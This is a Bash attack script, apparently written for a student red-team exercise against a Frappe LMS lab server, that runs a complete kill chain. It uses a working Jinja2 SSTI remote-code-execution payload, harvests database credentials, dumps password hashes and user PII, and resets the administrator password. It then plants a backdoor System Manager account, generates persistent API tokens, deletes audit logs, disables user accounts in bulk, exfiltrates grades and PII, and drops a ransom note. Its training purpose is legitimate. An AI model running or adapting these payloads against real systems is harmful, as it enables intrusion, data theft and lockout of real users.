#!/bin/bash
# ============================================================
# PKL BSSN Dit.KSS PM - Kelompok 11
# SERANGAN 2: Credential Chain & Application-Level Takeover
# Jalankan dari Kali (10.10.0.5) — jalankan restore_lms.sh dulu
#
# Attack Chain:
#   SSTI RCE → DB Credential Harvest → Admin Password Reset
#   → Frappe API Login → Backdoor Admin → Token C2
#   → Mass Account Lockout → PII Exfiltration
#
# MITRE ATT&CK:
#   T1190  - Exploit Public-Facing Application (SSTI initial access)
#   T1552  - Unsecured Credentials (DB config harvest)
#   T1078  - Valid Accounts (admin credential reset & reuse)
#   T1098  - Account Manipulation (backdoor admin user)
#   T1530  - Data from Cloud Storage Object (API exfiltration)
#   T1531  - Account Access Removal (mass lockout)
#   T1070  - Indicator Removal (audit log deletion)
#
# Perbedaan dari Serangan 1:
#   Serangan 1 → System-level (SSTI → shell → ransomware file)
#   Serangan 2 → Application-level (cred chain → admin → mass lockout)
#
# CONSTRAINT: NIM 2322101895 TIDAK BOLEH dimodifikasi sama sekali
# ============================================================

TARGET_IP="10.10.0.10"
TARGET="http://${TARGET_IP}"
ATTACKER_IP="10.10.0.5"
ENDPOINT="/api/method/lms.api.course_search_preview"
POPEN_INDEX=513

NEW_ADMIN_PASS="K3l0mp0k11!"                     # Password baru untuk Administrator
BACKDOOR_USER="it.support@frappe.lms"            # Akun backdoor yang dibuat
BACKDOOR_PASS="S3rv1ceD3sk!2024"                 # Password akun backdoor
PROTECTED_NIM="2322101895"                       # CONSTRAINT: skip selalu

LOG="attack2_log_$(date +%Y%m%d_%H%M%S).txt"
LOOT_DIR="loot2_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$LOOT_DIR"

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; CYAN='\033[0;36m'; NC='\033[0m'; BOLD='\033[1m'

log()   { echo -e "${GREEN}[$(date +%H:%M:%S)] $1${NC}" | tee -a "$LOG"; }
warn()  { echo -e "${YELLOW}[!] $1${NC}" | tee -a "$LOG"; }
loot()  { echo -e "${CYAN}[LOOT] $1${NC}" | tee -a "$LOG"; }
phase() {
    echo "" | tee -a "$LOG"
    echo -e "${BOLD}${BLUE}╔══════════════════════════════════════════╗${NC}" | tee -a "$LOG"
    echo -e "${BOLD}${BLUE}║  PHASE $1: $2${NC}" | tee -a "$LOG"
    echo -e "${BOLD}${BLUE}╚══════════════════════════════════════════╝${NC}" | tee -a "$LOG"
    echo "" | tee -a "$LOG"
    sleep 1
}

# ---- SSTI HELPER (sama seperti Serangan 1) ----
# CMD di-encode base64 untuk hindari konflik Jinja2 syntax
ssti_exec() {
    local CMD="$1"
    local TIMEOUT="${2:-15}"
    local CMD_B64
    CMD_B64=$(printf '%s' "$CMD" | base64 -w 0)
    local PAYLOAD="{{''.__class__.__mro__[1].__subclasses__()[POPEN_IDX](['bash','-c','echo ${CMD_B64}|base64 -d|bash'],stdout=-1,stderr=-1).communicate()[0].decode('utf-8','ignore')}}"
    PAYLOAD="${PAYLOAD//POPEN_IDX/$POPEN_INDEX}"
    curl -s -X POST "${TARGET}${ENDPOINT}" \
        --data-urlencode "query=${PAYLOAD}" \
        -H "Content-Type: application/x-www-form-urlencoded" \
        --connect-timeout 5 --max-time "$TIMEOUT" 2>/dev/null \
        | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('message',d))" 2>/dev/null \
        || echo "ERROR"
}

# ============================================================
# BANNER
# ============================================================
echo -e "${BOLD}${RED}"
echo "  ╔══════════════════════════════════════════════════╗"
echo "  ║   PKL BSSN - CYBER KILL CHAIN DEMO               ║"
echo "  ║   SERANGAN 2: Credential Chain & App Takeover    ║"
echo "  ║   Kelompok 11 - BSSN Dit.KSS PM                  ║"
echo "  ╚══════════════════════════════════════════════════╝"
echo -e "${NC}"

# ---- PRE-FLIGHT ----
log "Target: $TARGET"
log "CONSTRAINT: NIM ${PROTECTED_NIM} dilindungi dari modifikasi"
log ""
log "Memverifikasi SSTI RCE tersedia..."

SSTI_CHECK=$(curl -s -X POST "${TARGET}${ENDPOINT}" \
    --data-urlencode "query={{7*7}}" \
    -H "Content-Type: application/x-www-form-urlencoded" 2>/dev/null \
    | python3 -c "import sys,json; print(json.load(sys.stdin).get('message',''))" 2>/dev/null)

if echo "$SSTI_CHECK" | grep -q "49"; then
    log "✓ SSTI RCE confirmed (7*7=${SSTI_CHECK})"
else
    warn "SSTI check: '${SSTI_CHECK}' — melanjutkan..."
fi
echo ""

# ============================================================
# PHASE 1: RECONNAISSANCE — Frappe API Enumeration
# ============================================================
phase 1 "RECONNAISSANCE — Frappe API Enumeration"

log "Enumerating Frappe REST API endpoints (unauthenticated)..."

# Probe endpoint status (tanpa auth)
for ENDPOINT_PATH in "/api/resource/User" "/api/resource/LMS Course" "/api/resource/LMS Enrollment" "/api/method/frappe.auth.get_logged_user"; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "${TARGET}${ENDPOINT_PATH}" 2>/dev/null)
    log "  ${ENDPOINT_PATH}: HTTP ${STATUS}"
done

# Enumerate courses tanpa auth (data publik yang bocor)
log "Mengambil data course tanpa autentikasi..."
COURSES_UNAUTH=$(curl -s "${TARGET}/api/resource/LMS Course?fields=[\"name\",\"title\",\"enrollment_count\",\"published\"]&limit=20" \
    -H "Accept: application/json" 2>/dev/null)
echo "$COURSES_UNAUTH" > "${LOOT_DIR}/recon_courses_unauth.json"
COURSE_COUNT=$(echo "$COURSES_UNAUTH" | python3 -c "
import sys, json
try:
    d = json.load(sys.stdin)
    items = d.get('data', [])
    for c in items[:5]:
        print(f\"  - {c.get('name','?')}: {c.get('title','?')} ({c.get('enrollment_count',0)} enrolled)\")
    print(f'Total: {len(items)} courses visible tanpa login')
except Exception as e:
    print(f'parse error: {e}')
" 2>/dev/null)
log "Courses (unauthenticated):\n$COURSES_UNAUTH_DISPLAY"
echo "$COURSES_UNAUTH" | python3 -c "
import sys, json
try:
    d = json.load(sys.stdin)
    items = d.get('data', [])
    for c in items[:5]:
        print(f\"  - {c.get('title','?')} ({c.get('enrollment_count',0)} enrolled)\")
    print(f'Total: {len(items)} courses visible')
except: pass
" 2>/dev/null | tee -a "$LOG"
loot "API enumeration: courses visible tanpa auth → ${LOOT_DIR}/recon_courses_unauth.json"

# Nmap scan (background)
nmap -sV "$TARGET_IP" -p 22,80,443,8000,3306 \
    -oN "${LOOT_DIR}/recon_nmap.txt" 2>/dev/null &
NMAP_PID=$!
log "Nmap scan berjalan di background (PID $NMAP_PID)..."

# ============================================================
# PHASE 2: WEAPONIZATION — Credential Harvest via SSTI + DB
# ============================================================
phase 2 "WEAPONIZATION — Credential Harvest from Database"

log "Menggunakan SSTI RCE untuk akses MariaDB dan harvest credentials..."

# Ambil site_config.json via SSTI (sama seperti Serangan 1, tapi ini langkah WEAPONIZATION di skenario ini)
SITE_CONFIG=$(ssti_exec "cat /home/frappe/frappe-bench/sites/lms.localhost/site_config.json")
echo "$SITE_CONFIG" > "${LOOT_DIR}/site_config.json"

DB_PASS=$(echo "$SITE_CONFIG" | python3 -c "
import sys, json
try:
    d = json.loads(sys.stdin.read())
    print(d.get('db_password','NOT_FOUND'))
except: print('PARSE_ERROR')
" 2>/dev/null)
DB_USER=$(echo "$SITE_CONFIG" | python3 -c "
import sys, json
try:
    d = json.loads(sys.stdin.read())
    print(d.get('db_user',''))
except: print('')
" 2>/dev/null)
loot "DB credentials harvested: db_user=${DB_USER} db_password=${DB_PASS}"

# Dump Frappe __Auth table (password hashes)
log "Dumping Frappe __Auth (password hashes)..."
AUTH_DUMP=$(ssti_exec "mysql -h mariadb -u ${DB_USER} -p${DB_PASS} ${DB_USER} -e \"SELECT doctype, name, SUBSTRING(password,1,50) AS pw_hash FROM __Auth ORDER BY name LIMIT 15;\" 2>&1")
echo "$AUTH_DUMP" > "${LOOT_DIR}/auth_hashes.txt"
log "Auth hashes:\n$AUTH_DUMP"
loot "Password hashes dumped → ${LOOT_DIR}/auth_hashes.txt"

# Dump tabUser (semua akun + PII)
log "Dumping tabUser (user enumeration)..."
USERS_DB=$(ssti_exec "mysql -h mariadb -u ${DB_USER} -p${DB_PASS} ${DB_USER} -e \"SELECT name, email, full_name, enabled, role_profile_name, last_login FROM tabUser LIMIT 20;\" 2>&1")
echo "$USERS_DB" > "${LOOT_DIR}/users_db_dump.txt"
log "DB users:\n$USERS_DB"
loot "User accounts dumped dari DB → ${LOOT_DIR}/users_db_dump.txt"

# Dump enrollment dan nilai (dari DB langsung)
log "Dumping LMS enrollment data via DB..."
ENROLL_DB=$(ssti_exec "mysql -h mariadb -u ${DB_USER} -p${DB_PASS} ${DB_USER} -e \"SELECT member, course, enrollment_date, progress FROM \`tabLMS Enrollment\` LIMIT 15;\" 2>&1")
echo "$ENROLL_DB" > "${LOOT_DIR}/enrollments_db.txt"
loot "Enrollment data: ${LOOT_DIR}/enrollments_db.txt"

# ============================================================
# PHASE 3: DELIVERY — Admin Password Reset & API Login
# ============================================================
phase 3 "DELIVERY — Admin Account Takeover via Credential Reset"

log "Mereset password Administrator menggunakan SSTI + Frappe Python API..."

# Reset password Administrator via bench virtualenv Python
# Ini berbeda dari Serangan 1 — bukan filesystem ransomware, tapi credential takeover
RESET_RESULT=$(ssti_exec "cd /home/frappe/frappe-bench && ./env/bin/python -c \"
import frappe
frappe.init(site='lms.localhost', sites_path='sites')
frappe.connect()
from frappe.utils.password import update_password
update_password('Administrator', '${NEW_ADMIN_PASS}')
frappe.db.commit()
frappe.destroy()
print('ADMIN_RESET_OK')
\"" 30)
log "Password reset result: $RESET_RESULT"

if echo "$RESET_RESULT" | grep -q "ADMIN_RESET_OK"; then
    loot "✓ Administrator password berhasil direset ke: ${NEW_ADMIN_PASS}"
else
    warn "Python reset gagal: $RESET_RESULT"
    warn "Mencoba fallback via DB langsung..."
    # Fallback: set new_password field di tabUser (Frappe auto-hash saat login)
    RESET_DB=$(ssti_exec "mysql -h mariadb -u ${DB_USER} -p${DB_PASS} ${DB_USER} -e \"UPDATE tabUser SET new_password='${NEW_ADMIN_PASS}' WHERE name='Administrator';\" 2>&1")
    log "DB fallback reset: $RESET_DB"
fi

sleep 3  # Tunggu Frappe clear cache

# Login ke Frappe REST API
log "Login ke Frappe REST API sebagai Administrator..."
LOGIN_RESP=$(curl -s -c "${LOOT_DIR}/admin_session.txt" -X POST \
    "${TARGET}/api/method/login" \
    --data "usr=Administrator&pwd=${NEW_ADMIN_PASS}" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -H "Accept: application/json" 2>/dev/null)
log "Login response: $LOGIN_RESP"

if echo "$LOGIN_RESP" | python3 -c "import sys,json; d=json.load(sys.stdin); exit(0 if 'Logged In' in str(d.get('message','')) or 'home_page' in d else 1)" 2>/dev/null; then
    loot "✓ AUTHENTICATED ke Frappe REST API sebagai Administrator!"
    loot "Session cookie: ${LOOT_DIR}/admin_session.txt"
else
    warn "Login mungkin gagal: $LOGIN_RESP"
fi

# Verifikasi sesi aktif
CURRENT_USER=$(curl -s -b "${LOOT_DIR}/admin_session.txt" \
    "${TARGET}/api/method/frappe.auth.get_logged_user" \
    -H "Accept: application/json" 2>/dev/null \
    | python3 -c "import sys,json; print(json.load(sys.stdin).get('message','NOT_LOGGED_IN'))" 2>/dev/null)
log "Logged in as: $CURRENT_USER"
if [ "$CURRENT_USER" = "Administrator" ]; then
    loot "✓ Session aktif: Administrator"
fi

# ============================================================
# PHASE 4: EXPLOITATION — Sensitive Data via Admin API
# ============================================================
phase 4 "EXPLOITATION — Sensitive Data Access via Admin Session"

log "Mengakses data sensitif via authenticated admin API session..."

# List semua users + PII lengkap
ALL_USERS=$(curl -s -b "${LOOT_DIR}/admin_session.txt" \
    "${TARGET}/api/resource/User?fields=[\"name\",\"email\",\"full_name\",\"username\",\"enabled\",\"last_login\",\"mobile_no\",\"birth_date\"]&limit=200" \
    -H "Accept: application/json" 2>/dev/null)
echo "$ALL_USERS" > "${LOOT_DIR}/all_users_pii.json"
USER_COUNT=$(echo "$ALL_USERS" | python3 -c "import sys,json; print(len(json.load(sys.stdin).get('data',[])))" 2>/dev/null)
loot "PII semua user: ${USER_COUNT} records → ${LOOT_DIR}/all_users_pii.json"

# LMS Quiz Submissions (nilai/grades)
QUIZ_SUBS=$(curl -s -b "${LOOT_DIR}/admin_session.txt" \
    "${TARGET}/api/resource/LMS Quiz Submission?fields=[\"name\",\"member\",\"quiz\",\"score\",\"result\",\"creation\"]&limit=100" \
    -H "Accept: application/json" 2>/dev/null)
echo "$QUIZ_SUBS" > "${LOOT_DIR}/quiz_submissions.json"
QUIZ_COUNT=$(echo "$QUIZ_SUBS" | python3 -c "import sys,json; print(len(json.load(sys.stdin).get('data',[])))" 2>/dev/null)
loot "Quiz/nilai data: ${QUIZ_COUNT} submissions → ${LOOT_DIR}/quiz_submissions.json"

# LMS Exercise Submissions
EXERCISE_SUBS=$(curl -s -b "${LOOT_DIR}/admin_session.txt" \
    "${TARGET}/api/resource/LMS Exercise Submission?fields=[\"name\",\"member\",\"exercise\",\"status\"]&limit=100" \
    -H "Accept: application/json" 2>/dev/null)
echo "$EXERCISE_SUBS" > "${LOOT_DIR}/exercise_submissions.json"
loot "Exercise data diambil → ${LOOT_DIR}/exercise_submissions.json"

# System settings (konfigurasi sensitif)
SYS_SETTINGS=$(curl -s -b "${LOOT_DIR}/admin_session.txt" \
    "${TARGET}/api/resource/System Settings" \
    -H "Accept: application/json" 2>/dev/null)
echo "$SYS_SETTINGS" > "${LOOT_DIR}/system_settings.json"
loot "System settings dumped → ${LOOT_DIR}/system_settings.json"

# ============================================================
# PHASE 5: INSTALLATION — Backdoor Admin Account
# ============================================================
phase 5 "INSTALLATION — Persistent Backdoor Account"

log "Membuat backdoor admin account: ${BACKDOOR_USER}..."

# Buat user via Frappe REST API
BACKDOOR_API=$(curl -s -b "${LOOT_DIR}/admin_session.txt" \
    -X POST "${TARGET}/api/resource/User" \
    -H "Content-Type: application/json" \
    -H "Accept: application/json" \
    -d "{
        \"doctype\": \"User\",
        \"email\": \"${BACKDOOR_USER}\",
        \"first_name\": \"IT\",
        \"last_name\": \"Support\",
        \"enabled\": 1,
        \"new_password\": \"${BACKDOOR_PASS}\",
        \"send_welcome_email\": 0,
        \"roles\": [{\"role\": \"System Manager\"}]
    }" 2>/dev/null)
log "API user creation: $BACKDOOR_API"

BACKDOOR_OK=0
if echo "$BACKDOOR_API" | grep -qi "it.support\|data\|name"; then
    BACKDOOR_OK=1
    loot "✓ Backdoor user dibuat via API: ${BACKDOOR_USER}"
else
    warn "API creation gagal, mencoba via SSTI + Frappe Python..."
    BACKDOOR_SSTI=$(ssti_exec "cd /home/frappe/frappe-bench && ./env/bin/python -c \"
import frappe
frappe.init(site='lms.localhost', sites_path='sites')
frappe.connect()
frappe.session.user = 'Administrator'
frappe.local.flags.ignore_permissions = True

try:
    u = frappe.get_doc({
        'doctype': 'User',
        'email': '${BACKDOOR_USER}',
        'first_name': 'IT',
        'last_name': 'Support',
        'enabled': 1,
        'new_password': '${BACKDOOR_PASS}',
        'send_welcome_email': 0
    })
    u.insert()
    u.add_roles('System Manager')
    frappe.db.commit()
    print('BACKDOOR_OK')
except Exception as e:
    # Mungkin sudah ada dari run sebelumnya
    try:
        frappe.db.set_value('User', '${BACKDOOR_USER}', 'enabled', 1)
        from frappe.utils.password import update_password
        update_password('${BACKDOOR_USER}', '${BACKDOOR_PASS}')
        frappe.db.commit()
        print('BACKDOOR_UPDATED')
    except Exception as e2:
        print(f'FAILED: {e2}')
frappe.destroy()
\"" 30)
    log "SSTI backdoor: $BACKDOOR_SSTI"
    if echo "$BACKDOOR_SSTI" | grep -q "BACKDOOR_OK\|BACKDOOR_UPDATED"; then
        BACKDOOR_OK=1
        loot "✓ Backdoor user dibuat via SSTI: ${BACKDOOR_USER}"
    fi
fi

if [ $BACKDOOR_OK -eq 1 ]; then
    echo "BACKDOOR_USER=${BACKDOOR_USER}" > "${LOOT_DIR}/backdoor_creds.txt"
    echo "BACKDOOR_PASS=${BACKDOOR_PASS}" >> "${LOOT_DIR}/backdoor_creds.txt"
    loot "Backdoor credentials saved → ${LOOT_DIR}/backdoor_creds.txt"
fi

# Generate API key untuk Administrator (persistent token-based access)
log "Generating API key untuk persistent token-based C2..."
APIKEY_RESP=$(curl -s -b "${LOOT_DIR}/admin_session.txt" \
    -X POST "${TARGET}/api/method/frappe.core.doctype.user.user.generate_keys" \
    -H "Content-Type: application/json" \
    -H "Accept: application/json" \
    -d "{\"user\": \"Administrator\"}" 2>/dev/null)
API_KEY=$(echo "$APIKEY_RESP" | python3 -c "import sys,json; d=json.load(sys.stdin); m=d.get('message',{}); print(m.get('api_key',''))" 2>/dev/null)
API_SECRET=$(echo "$APIKEY_RESP" | python3 -c "import sys,json; d=json.load(sys.stdin); m=d.get('message',{}); print(m.get('api_secret',''))" 2>/dev/null)

if [ -n "$API_KEY" ] && [ "$API_KEY" != "None" ]; then
    loot "✓ Admin API key generated: ${API_KEY}"
    {
        echo "API_KEY=${API_KEY}"
        echo "API_SECRET=${API_SECRET}"
        echo "AUTH_HEADER=Authorization: token ${API_KEY}:${API_SECRET}"
    } > "${LOOT_DIR}/api_credentials.txt"
    loot "API credentials → ${LOOT_DIR}/api_credentials.txt"
else
    warn "API key generation: $APIKEY_RESP"
    API_KEY=""
fi

# ============================================================
# PHASE 6: COMMAND & CONTROL — Token-based Persistent Access
# ============================================================
phase 6 "COMMAND & CONTROL — Token-based Persistent C2"

log "Mendemokan akses C2 berbasis API token (session-independent)..."

# Verifikasi backdoor user bisa login
log "Memverifikasi backdoor account login..."
BACKDOOR_LOGIN=$(curl -s -c "${LOOT_DIR}/backdoor_session.txt" -X POST \
    "${TARGET}/api/method/login" \
    --data "usr=${BACKDOOR_USER}&pwd=${BACKDOOR_PASS}" \
    -H "Content-Type: application/x-www-form-urlencoded" 2>/dev/null)
if echo "$BACKDOOR_LOGIN" | grep -qi "logged in\|home_page"; then
    loot "✓ Backdoor account CONFIRMED: ${BACKDOOR_USER}"
else
    warn "Backdoor login: $BACKDOOR_LOGIN"
fi

# Test API token (tidak butuh session cookie)
if [ -n "$API_KEY" ]; then
    TOKEN_TEST=$(curl -s "${TARGET}/api/method/frappe.auth.get_logged_user" \
        -H "Authorization: token ${API_KEY}:${API_SECRET}" \
        -H "Accept: application/json" 2>/dev/null \
        | python3 -c "import sys,json; print(json.load(sys.stdin).get('message','FAILED'))" 2>/dev/null)
    log "Token-based auth — logged in as: $TOKEN_TEST"
    if [ "$TOKEN_TEST" = "Administrator" ]; then
        loot "✓ API token C2 channel aktif (session-independent, persistent)"
    fi

    # Akses grade data via token
    GRADE_TOKEN=$(curl -s \
        "${TARGET}/api/resource/LMS Quiz Submission?fields=[\"member\",\"quiz\",\"score\",\"result\"]&limit=10" \
        -H "Authorization: token ${API_KEY}:${API_SECRET}" \
        -H "Accept: application/json" 2>/dev/null)
    echo "$GRADE_TOKEN" > "${LOOT_DIR}/c2_grade_access.json"
    loot "Grade data diakses via C2 token → ${LOOT_DIR}/c2_grade_access.json"
fi

# Hapus activity log untuk cover tracks
log "Menghapus audit trail (activity log)..."
CLEAR_LOG=$(ssti_exec "mysql -h mariadb -u ${DB_USER} -p${DB_PASS} ${DB_USER} -e 'DELETE FROM \`tabActivity Log\` WHERE user=\"Administrator\" ORDER BY creation DESC LIMIT 100;SELECT ROW_COUNT() as deleted;' 2>&1")
log "Activity log cleared: $CLEAR_LOG"
if echo "$CLEAR_LOG" | grep -qE "deleted|[0-9]+"; then
    loot "✓ Audit log tampered — jejak attacker dihapus (T1070)"
fi

# ============================================================
# PHASE 7: ACTIONS ON OBJECTIVES — Mass Lockout + Data Exfil
# ============================================================
phase 7 "ACTIONS ON OBJECTIVES — Mass Lockout & PII Exfiltration"

log "CONSTRAINT: NIM ${PROTECTED_NIM} DILINDUNGI — tidak akan dimodifikasi"
log "Mengeksekusi mass account lockout untuk semua user biasa..."

# Mass disable semua user kecuali: Administrator, Guest, backdoor, dan NIM yang dilindungi
LOCKOUT_RESULT=$(ssti_exec "cd /home/frappe/frappe-bench && ./env/bin/python -c \"
import frappe
frappe.init(site='lms.localhost', sites_path='sites')
frappe.connect()
frappe.local.flags.ignore_permissions = True

users = frappe.get_list('User',
    filters={'enabled': 1, 'name': ['not in', ['Administrator', 'Guest', '${BACKDOOR_USER}']]},
    fields=['name', 'username']
)

locked = 0
skipped = 0
protected = []

for u in users:
    name = u.get('name', '')
    username = u.get('username', '')
    # CONSTRAINT: skip jika mengandung NIM yang dilindungi
    if '${PROTECTED_NIM}' in name or '${PROTECTED_NIM}' in str(username):
        skipped += 1
        protected.append(name)
        continue
    frappe.db.set_value('User', name, 'enabled', 0)
    locked += 1

frappe.db.commit()
frappe.destroy()
print(f'LOCKED:{locked} SKIPPED:{skipped} PROTECTED:{protected}')
\"" 30)
log "Mass lockout: $LOCKOUT_RESULT"
echo "$LOCKOUT_RESULT" > "${LOOT_DIR}/lockout_result.txt"

LOCKED_COUNT=$(echo "$LOCKOUT_RESULT" | grep -oP 'LOCKED:\K[0-9]+' || echo "?")
loot "✓ Mass account lockout: ${LOCKED_COUNT} akun di-disable!"
loot "NIM ${PROTECTED_NIM} DIPROTEKSI (tidak disentuh)"

# Exfiltrate complete PII dataset
log "Mengeksfiltrasi data PII lengkap ke attacker..."
EXFIL_FULL=$(curl -s -b "${LOOT_DIR}/admin_session.txt" \
    "${TARGET}/api/resource/User?fields=[\"name\",\"email\",\"full_name\",\"username\",\"mobile_no\",\"birth_date\",\"last_login\",\"enabled\"]&limit=500" \
    -H "Accept: application/json" 2>/dev/null)
echo "$EXFIL_FULL" > "${LOOT_DIR}/EXFILTRATED_user_pii.json"
EXFIL_COUNT=$(echo "$EXFIL_FULL" | python3 -c "import sys,json; print(len(json.load(sys.stdin).get('data',[])))" 2>/dev/null)
loot "PII exfiltration: ${EXFIL_COUNT} user records → ${LOOT_DIR}/EXFILTRATED_user_pii.json"

# Exfiltrate semua data nilai
EXFIL_GRADES=$(curl -s -b "${LOOT_DIR}/admin_session.txt" \
    "${TARGET}/api/resource/LMS Quiz Submission?fields=[\"member\",\"quiz\",\"score\",\"result\",\"time_taken\",\"creation\"]&limit=500" \
    -H "Accept: application/json" 2>/dev/null)
echo "$EXFIL_GRADES" > "${LOOT_DIR}/EXFILTRATED_grades.json"
GRADES_COUNT=$(echo "$EXFIL_GRADES" | python3 -c "import sys,json; print(len(json.load(sys.stdin).get('data',[])))" 2>/dev/null)
loot "Grade exfiltration: ${GRADES_COUNT} records → ${LOOT_DIR}/EXFILTRATED_grades.json"

# Ransom note via SSTI (file di server)
ssti_exec "cat > /home/frappe/frappe-bench/sites/lms.localhost/RANSOM_NOTE_V2.txt << 'EOF'
======================================
  APPLICATION-LEVEL BREACH - KELOMPOK 11
======================================
Attack Chain:
  SSTI RCE → DB Credential Harvest
  → Admin Password Reset (K3l0mp0k11!)
  → Frappe API Takeover
  → Backdoor Admin: it.support@frappe.lms
  → Mass Account Lockout
  → PII Data Exfiltrated

Semua akun pengguna telah DIKUNCI (enabled=0).
Data PII & nilai telah DIEKSFILTRASI.
API key admin telah dibuat oleh attacker.
Audit log telah dihapus.

INI ADALAH SIMULASI - PKL BSSN Dit.KSS PM
Kelompok 11 - Politeknik Siber dan Sandi Negara

Untuk restore: bash ~/restore_lms2.sh di LMS VM
======================================
EOF" > /dev/null
log "Ransom note dropped: RANSOM_NOTE_V2.txt"

# Wait for nmap
wait $NMAP_PID 2>/dev/null
log "Nmap scan selesai → ${LOOT_DIR}/recon_nmap.txt"

# ============================================================
# ATTACK 2 SUMMARY
# ============================================================
echo "" | tee -a "$LOG"
echo -e "${RED}${BOLD}" | tee -a "$LOG"
echo "  ╔════════════════════════════════════════════════════╗" | tee -a "$LOG"
echo "  ║       SERANGAN 2 COMPLETE - KELOMPOK 11            ║" | tee -a "$LOG"
echo "  ╚════════════════════════════════════════════════════╝" | tee -a "$LOG"
echo -e "${NC}" | tee -a "$LOG"

echo -e "${CYAN}Attack Chain berhasil dieksekusi:${NC}" | tee -a "$LOG"
echo "  SSTI RCE → DB Cred Harvest → Admin Password Reset" | tee -a "$LOG"
echo "  → Frappe API Login → Backdoor Admin → API Token C2" | tee -a "$LOG"
echo "  → Mass Account Lockout → PII Exfiltration" | tee -a "$LOG"
echo "" | tee -a "$LOG"

echo -e "${CYAN}MITRE ATT&CK Coverage Serangan 2:${NC}" | tee -a "$LOG"
echo "  T1190  - Exploit Public-Facing Application (SSTI initial access)" | tee -a "$LOG"
echo "  T1552  - Unsecured Credentials (DB config → db_password)" | tee -a "$LOG"
echo "  T1078  - Valid Accounts (admin credential reset & reuse)" | tee -a "$LOG"
echo "  T1098  - Account Manipulation (backdoor admin user dibuat)" | tee -a "$LOG"
echo "  T1530  - Data from Cloud Storage Object (API mass exfil)" | tee -a "$LOG"
echo "  T1531  - Account Access Removal (mass account lockout)" | tee -a "$LOG"
echo "  T1070  - Indicator Removal (audit log deletion)" | tee -a "$LOG"
echo "" | tee -a "$LOG"

echo -e "${CYAN}Perbedaan Serangan 1 vs Serangan 2:${NC}" | tee -a "$LOG"
echo "  SERANGAN 1  → System-level: RCE → file ransomware → Frappe down" | tee -a "$LOG"
echo "  SERANGAN 2  → App-level: cred chain → admin takeover → data breach" | tee -a "$LOG"
echo "" | tee -a "$LOG"

echo -e "${CYAN}Loot files:${NC}" | tee -a "$LOG"
ls -la "${LOOT_DIR}/"
echo ""
echo -e "${CYAN}Attack log:${NC} $LOG"
echo ""
echo -e "${GREEN}NIM ${PROTECTED_NIM} DILINDUNGI — tidak dimodifikasi.${NC}" | tee -a "$LOG"
echo -e "${GREEN}Siap untuk Blue Team forensics!${NC}"
echo ""
echo -e "${YELLOW}Indicators of Compromise (IoC) untuk Blue Team:${NC}"
echo "  [NEW USER]   ${BACKDOOR_USER} — System Manager role"
echo "  [ADMIN PASS] Administrator password diubah"
if [ -n "$API_KEY" ]; then
echo "  [API KEY]    ${API_KEY} — persistent token access"
fi
echo "  [DB QUERY]   Multiple SELECT/UPDATE dari container ke mariadb"
echo "  [FILE]       /home/frappe/.../RANSOM_NOTE_V2.txt"
echo "  [LOG GAP]    tabActivity Log — missing entries (deleted)"
echo ""
echo -e "  → Restore: bash ~/restore_lms2.sh di LMS VM"
